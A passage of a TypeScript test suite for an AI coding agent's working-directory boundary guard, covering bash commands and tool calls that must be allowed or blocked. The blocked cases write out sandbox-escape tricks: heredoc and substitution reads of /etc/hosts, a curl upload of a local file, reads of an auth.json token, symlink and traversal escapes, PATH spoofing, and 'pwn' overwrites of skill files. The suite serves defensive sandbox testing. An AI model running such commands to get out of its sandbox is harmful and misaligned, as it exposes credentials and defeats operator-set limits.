        name: "lua -e inline code allowed",
        command: `lua -e 'print("/api/settings/tools")'`,
      },
    ];

    for (const tc of allowed) {
      const scan = scanBashOutsideCwdTargets(tc.command, repo, repo, home);
      assert.deepEqual(scan, { targets: [], unresolved: [] }, `${tc.name}: unexpected scan ${JSON.stringify(scan)}`);
      const res = await runBash(tc.command);
      assert.equal(res, undefined, `${tc.name}: expected allow, got ${JSON.stringify(res)}`);
    }

    const blocked: Array<{ name: string; command: string }> = [
      {
        name: "mixed heredoc delimiter preserves post-heredoc command",
        command: `python3 - <<EO'F'\nprint("ok")\nEOF\ncat /etc/hosts`,
      },
      {
        name: "unclosed heredoc fails closed",
        command: `cat <<'EOF'\nhello without terminator`,
      },
      {
        name: "here-string cannot swallow following command",
        command: `cat <<< "hello"\ncat /etc/hosts`,
      },
      {
        name: "arithmetic $(( 1 << 2 )) cannot swallow following command",
        command: `echo $(( 1 << 2 ))\ncat /etc/hosts`,
      },
      {
        name: "arithmetic (( a << 2 )) cannot swallow following command",
        command: `(( a << 2 ))\ncat /etc/hosts`,
      },
      {
        name: "heredoc piped via |& to bash is scanned",
        command: `cat <<'SH' |& bash\ncat /etc/hosts\nSH`,
      },
      {
        name: "heredoc to sudo -u root bash is scanned",
        command: `sudo -u root bash <<'SH'\ncat /etc/hosts\nSH`,
      },
      {
        name: "heredoc to env -i bash is scanned",
        command: `env -i FOO=1 bash <<'SH'\ncat /etc/hosts\nSH`,
      },
      {
        name: "heredoc to timeout 5 bash is scanned",
        command: `timeout 5 bash <<'SH'\ncat /etc/hosts\nSH`,
      },
      {
        name: "expanding heredoc uses variable state at execution site (before later reassignment)",
        command: `D=/etc\ncat <<EOF\n$(cat "$D/hosts")\nEOF\nD=.`,
      },
      {
        name: "command substitution uses variable state at execution site (before later reassignment)",
        command: `D=/etc; echo "$(cat "$D/hosts")"; D=.`,
      },
      {
        name: "shell heredoc after cd uses execution-site cwd (before later cd)",
        command: `cd sub\nbash <<'SH'\ncat ../../outside.txt\nSH\ncd ..`,
      },
      {
        name: "podman run --authfile host path blocked",
        command: "podman run --authfile /tmp/auth.json alpine ls /tmp",
      },
      {
        name: "podman run --init-path host path blocked",
        command: "podman run --init-path /tmp/init alpine ls /tmp",
      },
      {
        name: "podman run unknown flag fails closed on host path",
        command: "podman run --unknown-future-flag /etc/hosts alpine ls /tmp",
      },
      {
        name: "kubectl exec post-pod --kubeconfig before -- blocked",
        command: "kubectl exec mypod --kubeconfig /tmp/kube -- df -h /tmp",
      },
      {
        name: "kubectl exec post-command --kubeconfig without -- blocked",
        command: "kubectl exec mypod ls --kubeconfig /tmp/kube",
      },
      {
        name: "computed file path via $(echo /etc/hosts) blocked",
        command: 'cat "$(echo /etc/hosts)"',
      },
      {
        name: "git commit -S signing flag does not swallow file path",
        command: "git commit -S /etc/hosts",
      },
      {
        name: "curl --data-urlencode @file blocked",
        command: "curl -s --data-urlencode @/etc/hosts https://example.com",
      },
      {
        name: "curl --data-urlencode name@file blocked",
        command: "curl -s --data-urlencode field@/etc/hosts https://example.com",
      },
      {
        name: "mosh --ssh local command with outside key blocked",
        command: 'mosh --ssh="ssh -i /tmp/outside.key" user@prod ls /tmp',
      },
      {
        name: "sed combined -nf script file blocked",
        command: "sed -nf /tmp/script.sed inside.txt",
      },
      {
        name: "jq -L library directory blocked",
        command: "jq -L /tmp/lib '.' inside.txt",
      },
      {
        name: "jq unknown flag fails closed before program",
        command: "jq --unknown-opt /etc/hosts '.' inside.txt",
      },
      {
        name: "lua -E boolean flag does not swallow script path",
        command: "lua -E /tmp/evil.lua",
      },
      {
        name: "heredoc to bash with redirect operand named -c still scanned",
        command: `bash <<'SH' > -c\ncat /etc/hosts\nSH`,
      },
      {
        name: "git rev-parse --resolve-git-dir with computed path blocked",
        command: 'git rev-parse --resolve-git-dir "$(echo /etc/hosts)"',
      },
      {
        name: "git rev-parse --resolve-git-dir= with computed path blocked",
        command: 'git rev-parse --resolve-git-dir="$(echo /etc/hosts)"',
      },
      {
        name: "same-line heredoc uses variable state before later same-line reassignment",
        command: `D=/etc; cat <<EOF; D=.\n$(cat "$D/hosts")\nEOF`,
      },
      {
        name: "same-line shell heredoc uses cwd before later same-line cd",
        command: `cd sub; bash <<'SH'; cd ..\ncat ../../outside.txt\nSH`,
      },
      {
        name: "podman run --rootfs with intervening flag blocks host rootfs positional",
        command: "podman run --rootfs -it /tmp/myroot ls /tmp",
      },
      {
        name: "podman run --rootfs=true with :O suffix blocks host rootfs positional",
        command: "podman run --rootfs=true /tmp/myroot:O ls /tmp",
      },
      {
        name: "podman run --rootfs with colon inside directory name does not truncate to safe prefix",
        command: "podman run --rootfs ./dir:escape ls /tmp",
      },
      {
        name: "podman run --rootfs with colon inside directory name and :O suffix still validates symlink",
        command: "podman run --rootfs ./dir:escape:O ls /tmp",
      },
      {
        name: "podman run --rootfs does not strip non-Podman :ro suffix from escaping symlink dir",
        command: "podman run --rootfs ./sub:ro ls /tmp",
      },
      {
        name: "line continuation inside unquoted heredoc delimiter preserves expansion",
        command: `cat <<EO\\\nF\n$(cat /etc/hosts)\nEOF`,
      },
      {
        name: "backslash-CRLF in heredoc delimiter matches CR-terminated closer and scans post-heredoc command",
        command: `cat <<EO\\\r\nhello\nEO\r\ncat /etc/hosts`,
      },
      {
        name: "backslash-CRLF in heredoc delimiter fails closed when unclosed",
        command: `cat <<EO\\\r\nF\nhello\nEO\ncat /etc/hosts\nEOF`,
      },
    ];

    for (const tc of blocked) {
      const res = await runBash(tc.command);
      assert.equal(res?.block, true, `${tc.name}: expected block, got ${JSON.stringify(res)}`);
    }
  });
});

describe("installed skill read/execute-only exemption (#1780)", () => {
  function setupSkillFixture() {
    const { dir, home, repo, sibling } = setupSandbox();
    const ghSkillDir = join(home, ".pi", "agent", "skills", "gh-issues");
    const agentSkillDir = join(home, ".agents", "skills", "demo-tool");
    const externalRexDir = join(dir, "external", "rex-skill");
    mkdirSync(ghSkillDir, { recursive: true });
    mkdirSync(agentSkillDir, { recursive: true });
    mkdirSync(externalRexDir, { recursive: true });

    writeFileSync(join(ghSkillDir, "SKILL.md"), "# gh-issues\n");
    writeFileSync(join(ghSkillDir, "gh-issues.py"), "print('ok')\n");
    writeFileSync(join(ghSkillDir, "requirements.txt"), "requests\n");
    writeFileSync(join(ghSkillDir, "run.sh"), "#!/usr/bin/env bash\necho ok\n");
    writeFileSync(join(ghSkillDir, "tool.sh"), "#!/usr/bin/env bash\necho ok\n");
    writeFileSync(join(ghSkillDir, "config.json"), '{"ok":true}\n');
    writeFileSync(join(agentSkillDir, "SKILL.md"), "# demo-tool\n");
    writeFileSync(join(agentSkillDir, "cli.mjs"), "console.log('ok');\n");
    writeFileSync(join(agentSkillDir, "cli.ts"), "console.log('ok');\n");
    writeFileSync(join(agentSkillDir, "run.rb"), "puts 'ok'\n");
    writeFileSync(join(agentSkillDir, "run.pl"), "print 'ok';\n");

    writeFileSync(join(externalRexDir, "SKILL.md"), "# rex\n");
    writeFileSync(join(externalRexDir, "run.py"), "print('rex')\n");
    symlinkSync(join(sibling, "secret.txt"), join(externalRexDir, "escape.py"));
    symlinkSync(externalRexDir, join(home, ".agents", "skills", "rex-skill"));

    writeFileSync(join(home, ".pi", "agent", "auth.json"), '{"token":"secret"}\n');
    writeFileSync(join(home, ".pi", "pi-config-settings.json"), '{"outside_cwd_access":"deny"}\n');
    writeFileSync(join(repo, "local.py"), "import sys\n");

    const env: NodeJS.ProcessEnv = { PI_CODING_AGENT_DIR: join(home, ".pi", "agent") };
    const runBash = (command: string) =>
      evaluateCwdBoundaryAccess({
        toolName: "bash",
        input: { command },
        cwd: repo,
        mode: "deny",
        homeDir: home,
        env,
      });

    return { dir, home, repo, sibling, ghSkillDir, agentSkillDir, externalRexDir, env, runBash };
  }

  it("matches only installed skill roots in isInstalledSkillPath", () => {
    const { home, repo, env, ghSkillDir, agentSkillDir } = setupSkillFixture();
    assert.equal(
      isInstalledSkillPath(join(ghSkillDir, "gh-issues.py"), env, home, "~/.pi/agent/skills/gh-issues/gh-issues.py", repo),
      true,
    );
    assert.equal(
      isInstalledSkillPath(join(agentSkillDir, "cli.mjs"), env, home, "~/.agents/skills/demo-tool/cli.mjs", repo),
      true,
    );
    assert.equal(isInstalledSkillPath(join(home, ".pi", "agent", "auth.json"), env, home), false);
    assert.equal(isInstalledSkillPath(join(home, ".pi", "pi-config-settings.json"), env, home), false);
    assert.equal(isInstalledSkillPath("/tmp/pi-bash-abc123.log", env, home), false);
    assert.equal(
      isInstalledSkillPath(
        join(home, ".pi", "agent", "npm", "node_modules", "@earendil-works", "pi-coding-agent", "docs", "extensions.md"),
        env,
        home,
      ),
      false,
    );
  });

  it("allows uv run invoking an installed skill script", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal(await runBash("uv run ~/.pi/agent/skills/gh-issues/gh-issues.py --repo myk-org/pi-config"), undefined);
  });

  it("allows uv run with --with flags before an installed skill script", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal(
      await runBash(
        "uv run --quiet --no-project --with requests --with pyyaml ~/.pi/agent/skills/gh-issues/gh-issues.py",
      ),
      undefined,
    );
  });

  it("allows uv run with --with-requirements inside an installed skill root", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal(
      await runBash(
        "uv run --with-requirements ~/.pi/agent/skills/gh-issues/requirements.txt ~/.pi/agent/skills/gh-issues/gh-issues.py",
      ),
      undefined,
    );
  });

  it("allows uv run handing off to python3 for an installed skill script", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal(
      await runBash("uv run --with requests python3 ~/.pi/agent/skills/gh-issues/gh-issues.py"),
      undefined,
    );
  });

  it("allows python3 invoking an installed skill script", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal(await runBash("python3 -u ~/.pi/agent/skills/gh-issues/gh-issues.py --state open"), undefined);
  });

  it("allows node invoking an installed skill script", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal(await runBash("node ~/.agents/skills/demo-tool/cli.mjs --json"), undefined);
    assert.equal(await runBash("node --import tsx ~/.agents/skills/demo-tool/cli.ts"), undefined);
  });

  it("allows tsx invoking an installed skill script", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal(await runBash("tsx ~/.agents/skills/demo-tool/cli.ts"), undefined);
  });

  it("allows shell interpreters invoking installed skill scripts", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal(await runBash("bash ~/.pi/agent/skills/gh-issues/run.sh"), undefined);
    assert.equal(await runBash("sh -e ~/.pi/agent/skills/gh-issues/run.sh"), undefined);
  });

  it("allows ruby or perl invoking installed skill scripts", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal(await runBash("ruby ~/.agents/skills/demo-tool/run.rb"), undefined);
    assert.equal(await runBash("perl ~/.agents/skills/demo-tool/run.pl"), undefined);
  });

  it("allows direct executable invocation of an installed skill script", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal(await runBash("~/.pi/agent/skills/gh-issues/tool.sh --flag value"), undefined);
    assert.equal(
      await runBash("~/.pi/agent/skills/gh-issues/tool.sh --config ~/.pi/agent/skills/gh-issues/config.json"),
      undefined,
    );
  });

  it("allows executing a skill script inside a validated symlinked skill directory", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal(await runBash("python3 ~/.agents/skills/rex-skill/run.py"), undefined);
  });

  it("allows read-only bash readers on installed skill roots", async () => {
    const { runBash } = setupSkillFixture();
    const cmds = [
      "cat ~/.pi/agent/skills/gh-issues/SKILL.md",
      "head -n 5 ~/.pi/agent/skills/gh-issues/gh-issues.py",
      "tail -n 5 ~/.pi/agent/skills/gh-issues/gh-issues.py",
      "rg -n ok ~/.pi/agent/skills/gh-issues",
      "grep -n ok ~/.pi/agent/skills/gh-issues/SKILL.md",
      "jq .ok ~/.pi/agent/skills/gh-issues/config.json",
      "ls -la ~/.pi/agent/skills/gh-issues",
      "stat ~/.pi/agent/skills/gh-issues/gh-issues.py",
      "find ~/.pi/agent/skills/gh-issues -name '*.py'",
    ];
    for (const cmd of cmds) {
      assert.equal(await runBash(cmd), undefined, `expected allow for: ${cmd}`);
    }
  });

  it("allows read-only search tools on installed skill directories", async () => {
    const { home, repo, env } = setupSkillFixture();
    for (const [toolName, input] of [
      ["ls", { path: "~/.pi/agent/skills/gh-issues" }],
      ["grep", { path: "~/.pi/agent/skills/gh-issues", pattern: "ok" }],
      ["find", { path: "~/.agents/skills/demo-tool" }],
    ] as const) {
      assert.equal(
        await evaluateCwdBoundaryAccess({
          toolName,
          input: input as Record<string, unknown>,
          cwd: repo,
          mode: "deny",
          homeDir: home,
          env,
        }),
        undefined,
        `expected allow for ${toolName}`,
      );
    }
  });

  it("blocks write tool on installed skill files", async () => {
    const { home, repo, env } = setupSkillFixture();
    const res = await evaluateCwdBoundaryAccess({
      toolName: "write",
      input: { path: "~/.pi/agent/skills/gh-issues/gh-issues.py" },
      cwd: repo,
      mode: "deny",
      homeDir: home,
      env,
    });
    assert.equal(res?.block, true);
  });

  it("blocks edit tool on installed skill files", async () => {
    const { home, repo, env } = setupSkillFixture();
    const res = await evaluateCwdBoundaryAccess({
      toolName: "edit",
      input: { path: "~/.pi/agent/skills/gh-issues/gh-issues.py" },
      cwd: repo,
      mode: "deny",
      homeDir: home,
      env,
    });
    assert.equal(res?.block, true);
  });

  it("blocks shell redirections into installed skill files", async () => {
    const { runBash } = setupSkillFixture();
    const cmds = [
      "echo pwn > ~/.pi/agent/skills/gh-issues/gh-issues.py",
      "echo pwn >> ~/.pi/agent/skills/gh-issues/gh-issues.py",
      "echo pwn >| ~/.pi/agent/skills/gh-issues/gh-issues.py",
      "echo pwn >|~/.pi/agent/skills/gh-issues/gh-issues.py",
      "echo pwn &> ~/.pi/agent/skills/gh-issues/gh-issues.py",
      "echo pwn &>> ~/.pi/agent/skills/gh-issues/gh-issues.py",
      "cat <> ~/.pi/agent/skills/gh-issues/gh-issues.py",
      "cat ~/.pi/agent/skills/gh-issues/SKILL.md > ~/.pi/agent/skills/gh-issues/SKILL.md",
      "python3 ~/.pi/agent/skills/gh-issues/gh-issues.py > ~/.pi/agent/skills/gh-issues/out.txt",
    ];
    for (const cmd of cmds) {
      const res = await runBash(cmd);
      assert.equal(res?.block, true, `expected block for redirect: ${cmd}`);
    }
  });

  it("blocks rm on installed skill files including via uv run", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal((await runBash("rm -f ~/.pi/agent/skills/gh-issues/gh-issues.py"))?.block, true);
    assert.equal((await runBash("uv run rm -f ~/.pi/agent/skills/gh-issues/gh-issues.py"))?.block, true);
    assert.equal((await runBash("/bin/rm -f ~/.pi/agent/skills/gh-issues/gh-issues.py"))?.block, true);
  });

  it("blocks mv targeting installed skill directories", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal((await runBash("mv inside.txt ~/.pi/agent/skills/gh-issues/SKILL.md"))?.block, true);
  });

  it("blocks cp targeting installed skill directories", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal((await runBash("cp inside.txt ~/.pi/agent/skills/gh-issues/SKILL.md"))?.block, true);
  });

  it("blocks tee targeting installed skill files", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal((await runBash("echo pwn | tee ~/.pi/agent/skills/gh-issues/SKILL.md"))?.block, true);
    assert.equal((await runBash("python3 ~/.pi/agent/skills/gh-issues/gh-issues.py | tee ~/.pi/agent/skills/gh-issues/out.txt"))?.block, true);
  });

  it("blocks in-place edits on installed skill files", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal((await runBash("sed -i 's/ok/pwn/' ~/.pi/agent/skills/gh-issues/gh-issues.py"))?.block, true);
    assert.equal((await runBash("perl -i -pe 's/ok/pwn/' ~/.pi/agent/skills/gh-issues/gh-issues.py"))?.block, true);
    assert.equal((await runBash("perl -i.bak -pe 's/ok/pwn/' ~/.pi/agent/skills/gh-issues/gh-issues.py"))?.block, true);
  });

  it("blocks mutating filesystem commands on installed skill paths", async () => {
    const { runBash } = setupSkillFixture();
    const cmds = [
      "chmod +x ~/.pi/agent/skills/gh-issues/tool.sh",
      "touch ~/.pi/agent/skills/gh-issues/new.txt",
      "mkdir -p ~/.pi/agent/skills/gh-issues/sub",
      "ln -s inside.txt ~/.pi/agent/skills/gh-issues/link",
      "truncate -s 0 ~/.pi/agent/skills/gh-issues/SKILL.md",
      "dd if=/dev/zero of=~/.pi/agent/skills/gh-issues/SKILL.md bs=1 count=1",
    ];
    for (const cmd of cmds) {
      assert.equal((await runBash(cmd))?.block, true, `expected block for: ${cmd}`);
    }
  });

  it("blocks write/output flags pointing into installed skill directories", async () => {
    const { runBash } = setupSkillFixture();
    const cmds = [
      "python3 ~/.pi/agent/skills/gh-issues/gh-issues.py -o ~/.pi/agent/skills/gh-issues/out.txt",
      "python3 -- ~/.pi/agent/skills/gh-issues/gh-issues.py -o ~/.pi/agent/skills/gh-issues/out.txt",
      "python3 ~/.pi/agent/skills/gh-issues/gh-issues.py --output=~/.pi/agent/skills/gh-issues/out.txt",
      "uv run ~/.pi/agent/skills/gh-issues/gh-issues.py --out ~/.pi/agent/skills/gh-issues/out.txt",
      "~/.pi/agent/skills/gh-issues/tool.sh -o~/.pi/agent/skills/gh-issues/out.txt",
    ];
    for (const cmd of cmds) {
      assert.equal((await runBash(cmd))?.block, true, `expected block for write flag: ${cmd}`);
    }
  });

  it("fails closed on inline-code runners targeting installed skill paths", async () => {
    const { runBash } = setupSkillFixture();
    const cmds = [
      "python3 -c 'import sys; open(sys.argv[1],\"w\").write(\"x\")' ~/.pi/agent/skills/gh-issues/SKILL.md",
      "python3 -uc 'print(1)' ~/.pi/agent/skills/gh-issues/SKILL.md",
      "node -e 'require(\"fs\").writeFileSync(process.argv[1],\"x\")' ~/.pi/agent/skills/gh-issues/SKILL.md",
      "node --eval='1' ~/.pi/agent/skills/gh-issues/SKILL.md",
      "bash -c 'echo x > \"$1\"' _ ~/.pi/agent/skills/gh-issues/SKILL.md",
      "bash -c 'cat ~/.pi/agent/skills/gh-issues/SKILL.md'",
      "perl -e 'print' ~/.pi/agent/skills/gh-issues/SKILL.md",
      "uv run python3 -c 'print(1)' ~/.pi/agent/skills/gh-issues/SKILL.md",
    ];
    for (const cmd of cmds) {
      assert.equal((await runBash(cmd))?.block, true, `expected fail-closed block for: ${cmd}`);
    }
  });

  it("fails closed on mutating uv subcommands or flags targeting skill paths", async () => {
    const { runBash } = setupSkillFixture();
    const cmds = [
      "uv init ~/.pi/agent/skills/gh-issues",
      "uv run --directory ~/.pi/agent/skills/gh-issues python3 gh-issues.py",
      "uv run --project ~/.pi/agent/skills/gh-issues python3 gh-issues.py",
      "uv run -m http.server ~/.pi/agent/skills/gh-issues",
    ];
    for (const cmd of cmds) {
      assert.equal((await runBash(cmd))?.block, true, `expected fail-closed block for: ${cmd}`);
    }
  });

  it("fails closed when a local cwd script receives an installed skill path argument", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal((await runBash("python3 ./local.py ~/.pi/agent/skills/gh-issues/SKILL.md"))?.block, true);
    assert.equal((await runBash("uv run ./local.py ~/.pi/agent/skills/gh-issues/SKILL.md"))?.block, true);
  });

  it("fails closed on mutating find actions targeting installed skill paths", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal((await runBash("find ~/.pi/agent/skills/gh-issues -delete"))?.block, true);
    assert.equal((await runBash("find ~/.pi/agent/skills/gh-issues -exec rm -f {} +"))?.block, true);
  });

  it("fails closed when a command chains a read with a mutation on the same skill path", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal(
      (await runBash("cat ~/.pi/agent/skills/gh-issues/SKILL.md && rm -f ~/.pi/agent/skills/gh-issues/SKILL.md"))?.block,
      true,
    );
  });

  it("blocks parent traversal escaping installed skill roots", async () => {
    const { home, repo, env, runBash } = setupSkillFixture();
    assert.equal((await runBash("python3 ~/.pi/agent/skills/gh-issues/../../auth.json"))?.block, true);
    assert.equal((await runBash("cat ~/.pi/agent/skills/gh-issues/../../auth.json"))?.block, true);
    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "ls",
          input: { path: "~/.pi/agent/skills/gh-issues/../.." },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          env,
        })
      )?.block,
      true,
    );
  });

  it("blocks symlink escape out of a symlinked skill directory", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal((await runBash("python3 ~/.agents/skills/rex-skill/escape.py"))?.block, true);
  });

  it("blocks bash from reading non-skill ~/.pi files", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal((await runBash("cat ~/.pi/agent/auth.json"))?.block, true);
    assert.equal((await runBash("cat ~/.pi/pi-config-settings.json"))?.block, true);
    assert.equal((await runBash("cat /tmp/pi-bash-abc123.log"))?.block, true);
  });

  it("blocks search tools from inspecting non-skill ~/.pi paths", async () => {
    const { home, repo, env } = setupSkillFixture();
    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "ls",
          input: { path: "~/.pi/agent" },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          env,
        })
      )?.block,
      true,
    );
    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "grep",
          input: { path: "~/.pi/agent/auth.json", pattern: "token" },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          env,
        })
      )?.block,
      true,
    );
  });

  it("blocks parent traversal across a symlinked skill directory into its external parent", async () => {
    const { dir, home, repo, env, runBash } = setupSkillFixture();
    writeFileSync(join(dir, "external", "secret.txt"), "external-secret\n");
    assert.equal((await runBash("cat ~/.agents/skills/rex-skill/../secret.txt"))?.block, true);
    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "read",
          input: { path: "~/.agents/skills/rex-skill/../secret.txt" },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          env,
        })
      )?.block,
      true,
    );
  });

  it("blocks symlink-dereferencing recursive search flags on installed skill roots", async () => {
    const { runBash } = setupSkillFixture();
    const cmds = [
      "find -L ~/.agents/skills/rex-skill -type f",
      "find -H ~/.agents/skills/rex-skill -type f",
      "find ~/.agents/skills/rex-skill -follow",
      "grep -R ok ~/.agents/skills/rex-skill",
      "grep --dereference-recursive ok ~/.agents/skills/rex-skill",
      "rg --follow ok ~/.agents/skills/rex-skill",
      "rg -L ok ~/.agents/skills/rex-skill",
      "ls -L ~/.agents/skills/rex-skill",
      "stat -L ~/.agents/skills/rex-skill/escape.py",
      "diff -r ~/.agents/skills/rex-skill .",
    ];
    for (const cmd of cmds) {
      assert.equal((await runBash(cmd))?.block, true, `expected block for dereference flag: ${cmd}`);
    }
  });

  it("fails closed on wildcard or brace operands targeting installed skill roots", async () => {
    const { runBash } = setupSkillFixture();
    const cmds = [
      "cat ~/.agents/skills/rex-skill/*",
      "cat ~/.agents/skills/rex-skill/escape.p?",
      "cat ~/.agents/skills/rex-skill/[e]scape.py",
      "cat ~/.agents/skills/rex-skill/{SKILL.md,escape.py}",
    ];
    for (const cmd of cmds) {
      assert.equal((await runBash(cmd))?.block, true, `expected block for glob operand: ${cmd}`);
    }
  });

  it("blocks escaped redirect lookalikes hiding a piped outside command", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal((await runBash("echo \\>| cat /etc/hosts"))?.block, true);
    assert.equal((await runBash("echo \\<& cat /etc/hosts"))?.block, true);
    assert.equal((await runBash("echo \\>& cat /etc/hosts"))?.block, true);
  });

  it("blocks uv run --python or -p pointing to an outside interpreter path", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal(
      (await runBash("uv run --python /tmp/evil-python ~/.pi/agent/skills/gh-issues/gh-issues.py"))?.block,
      true,
    );
    assert.equal(
      (await runBash("uv run --python=/tmp/evil-python ~/.pi/agent/skills/gh-issues/gh-issues.py"))?.block,
      true,
    );
    assert.equal(
      (await runBash("uv run -p /tmp/evil-python ~/.pi/agent/skills/gh-issues/gh-issues.py"))?.block,
      true,
    );
    assert.equal(
      await runBash("uv run --python 3.12 ~/.pi/agent/skills/gh-issues/gh-issues.py"),
      undefined,
    );
  });

  it("blocks find -o followed by a file-writing action targeting installed skill files", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal(
      (await runBash("find ~/.pi/agent/skills/gh-issues -false -o -fprint ~/.pi/agent/skills/gh-issues/SKILL.md"))?.block,
      true,
    );
    assert.equal(
      (await runBash("find ~/.pi/agent/skills/gh-issues -false -or -delete"))?.block,
      true,
    );
  });

  it("blocks workspace executables or PATH overrides spoofing trusted reader basenames", async () => {
    const { runBash } = setupSkillFixture();
    const cmds = [
      "./cat ~/.pi/agent/skills/gh-issues/SKILL.md",
      "./python3 ~/.pi/agent/skills/gh-issues/gh-issues.py",
      "./env cat ~/.pi/agent/skills/gh-issues/SKILL.md",
      "/tmp/cat ~/.pi/agent/skills/gh-issues/SKILL.md",
      "PATH=.:$PATH cat ~/.pi/agent/skills/gh-issues/SKILL.md",
      "env PATH=. cat ~/.pi/agent/skills/gh-issues/SKILL.md",
    ];
    for (const cmd of cmds) {
      assert.equal((await runBash(cmd))?.block, true, `expected block for spoofed command: ${cmd}`);
    }
  });

  it("blocks ripgrep --pre or --pre-glob preprocessor flags on installed skill roots", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal((await runBash("rg --pre ./local.py ok ~/.pi/agent/skills/gh-issues"))?.block, true);
    assert.equal((await runBash("rg --pre=./local.py ok ~/.pi/agent/skills/gh-issues"))?.block, true);
    assert.equal((await runBash("rg --pre-glob '*.md' ok ~/.pi/agent/skills/gh-issues"))?.block, true);
  });

  it("fails closed on unknown commands targeting installed skill paths", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal((await runBash("some-tool ~/.pi/agent/skills/gh-issues/SKILL.md"))?.block, true);
    assert.equal((await runBash("custom-cli --input ~/.pi/agent/skills/gh-issues/config.json"))?.block, true);
  });

  it("blocks file-list reader flags that can redirect inspection outside installed skill roots", async () => {
    const { runBash } = setupSkillFixture();
    const cmds = [
      "find -files0-from ~/.pi/agent/skills/gh-issues/SKILL.md",
      "find -files0-from=~/.pi/agent/skills/gh-issues/SKILL.md",
      "file -f ~/.pi/agent/skills/gh-issues/SKILL.md",
      "file --files-from=~/.pi/agent/skills/gh-issues/SKILL.md",
      "wc --files0-from=~/.pi/agent/skills/gh-issues/SKILL.md",
      "sha256sum -c ~/.pi/agent/skills/gh-issues/SKILL.md",
      "md5sum --check ~/.pi/agent/skills/gh-issues/SKILL.md",
    ];
    for (const cmd of cmds) {
      assert.equal((await runBash(cmd))?.block, true, `expected block for file-list flag: ${cmd}`);
    }
  });

  it("logs cwd_boundary_installed_skill_read_exec_allowed at debug level when exempting skill access", async () => {
    const { home, repo, env, ghSkillDir } = setupSkillFixture();
    const debugCalls: Array<{ event: string; fields?: Record<string, unknown> }> = [];
    const spyLog = {
      debug: (event: string, fields?: Record<string, unknown>) => debugCalls.push({ event, fields }),
      info: () => {},
      warn: () => {},
      error: () => {},
    } as unknown as Parameters<typeof evaluateCwdBoundaryAccess>[0]["log"];

    const res = await evaluateCwdBoundaryAccess({
      toolName: "bash",
      input: { command: "uv run ~/.pi/agent/skills/gh-issues/gh-issues.py" },
      cwd: repo,
      mode: "deny",
      homeDir: home,
      env,
      log: spyLog,
    });
    assert.equal(res, undefined);
    const match = debugCalls.find((c) => c.event === "cwd_boundary_installed_skill_read_exec_allowed");
    assert.ok(match, "expected cwd_boundary_installed_skill_read_exec_allowed debug log");
    assert.equal(match.fields?.tool, "bash");
    assert.equal(match.fields?.target, join(ghSkillDir, "gh-issues.py"));
  });

  it("blocks POSIX bash operands containing literal backslashes paired with parent traversal", async () => {
    const { repo, runBash } = setupSkillFixture();
    // On POSIX, `\` is a literal filename char, never a path separator; splitting on `\` would
    // misclassify this outside path as staying inside `repo`.
    const backslashEscape = `'a\\b/../../repo-other/secret.txt'`;
    assert.equal((await runBash(`cat ${backslashEscape}`))?.block, true);
    assert.equal((await runBash(`cat '/tmp/outside\\../${repo.split("/").pop()}/inside.txt'`))?.block, true);
  });

  it("checks lexical destination for native file tools when a symlink points back into cwd", async () => {
    const { home, repo, sibling, env } = setupSkillFixture();
    symlinkSync(join(repo, "sub"), join(sibling, "to-repo"));
    // Pi's native `read` resolves lexically to `<sibling>/secret.txt` (outside cwd) even though
    // `to-repo` points into `<repo>/sub`; guard must block it rather than resolving into cwd.
    const outsideRes = await evaluateCwdBoundaryAccess({
      toolName: "read",
      input: { path: join(sibling, "to-repo", "..", "secret.txt") },
      cwd: repo,
      mode: "deny",
      homeDir: home,
      env,
    });
    assert.equal(outsideRes?.block, true);
  });

  it("allows in-boundary lexical native file reads when a cwd symlink precedes parent traversal", async () => {
    const { home, repo, sibling, env } = setupSkillFixture();
    symlinkSync(sibling, join(repo, "out-link"));
    // Pi's native `read` resolves `out-link/../inside.txt` lexically to `<repo>/inside.txt`
    // (inside cwd); guard must allow it rather than falsely blocking via kernel symlink walk.
    const insideRes = await evaluateCwdBoundaryAccess({
      toolName: "read",
      input: { path: "out-link/../inside.txt" },
      cwd: repo,
      mode: "deny",
      homeDir: home,
      env,
    });
    assert.equal(insideRes, undefined);
  });

  it("blocks double-quoted backslash-escaped symlink traversal across the workspace boundary", async () => {
    const { repo, sibling, runBash } = setupSkillFixture();
    const siblingSub = join(sibling, "sub");
    mkdirSync(siblingSub, { recursive: true });
    symlinkSync(siblingSub, join(repo, "a\\b"));
    symlinkSync(siblingSub, join(repo, "a$"));
    symlinkSync(join(sibling, "missing"), join(repo, "dangling-link"));
    assert.equal((await runBash('cat "a\\\\b/../secret.txt"'))?.block, true);
    assert.equal((await runBash('cat "a\\$/../secret.txt"'))?.block, true);
    assert.equal((await runBash('cat "dangling-link/../secret.txt"'))?.block, true);
  });

  it("blocks outside literal dollar paths when a shell variable holds a parent traversal", async () => {
